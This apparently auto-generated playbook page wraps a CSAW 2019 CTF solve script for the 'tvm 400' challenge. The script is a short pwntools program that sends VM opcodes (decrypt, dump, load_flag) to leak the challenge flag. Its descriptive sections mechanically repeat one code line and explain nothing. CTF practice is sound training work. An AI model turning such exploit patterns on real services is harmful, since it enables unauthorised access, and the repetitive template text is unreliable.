# tvm 400

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-00382E15691FDDE7`
> Repository: perfectblue/ctf-writeups
> Original path: 2019/csaw-ctf-2019-quals/tvm-400/solve.py
> Source: https://github.com/perfectblue/ctf-writeups/blob/db9b964bf35c210567ea508383e91a9c423adaee/2019/csaw-ctf-2019-quals/tvm-400/solve.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** 2019
**Difficulty:** 

## Description

r = remote("pwn.chal.csaw.io", 1007) r.recvuntil("bytecode:")

## Concept

r = remote("pwn.chal.csaw.io", 1007) r.recvuntil("bytecode:")

## Objective

Use the documented tvm 400 script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- tvm 400
- binary_exploitation

## Tools

pwntools

## Phases

### analysis: Review the documented script

r = remote("pwn.chal.csaw.io", 1007) r.recvuntil("bytecode:")

**Expected:** The script's inputs and assumptions match the target.

### exploitation: tvm 400

Run the documented tvm 400 script with challenge-specific values.

```python
from pwn import *

r = process("./TVM")
#r = remote("pwn.chal.csaw.io", 1007)
#r.recvuntil("bytecode:")

load_flag = "\xd9"
dump = "\xdd"
decrypt = "\x7f"
mov = "\x88"
kbx = "\x0b"
movi = "\x89"

payload = decrypt
payload += dump
payload += load_flag
payload += dump

r.sendline(payload)
r.interactive()
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `perfectblue/ctf-writeups`
- Path: `2019/csaw-ctf-2019-quals/tvm-400/solve.py`
- Commit: `db9b964bf35c210567ea508383e91a9c423adaee`
- URL: https://github.com/perfectblue/ctf-writeups/blob/db9b964bf35c210567ea508383e91a9c423adaee/2019/csaw-ctf-2019-quals/tvm-400/solve.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
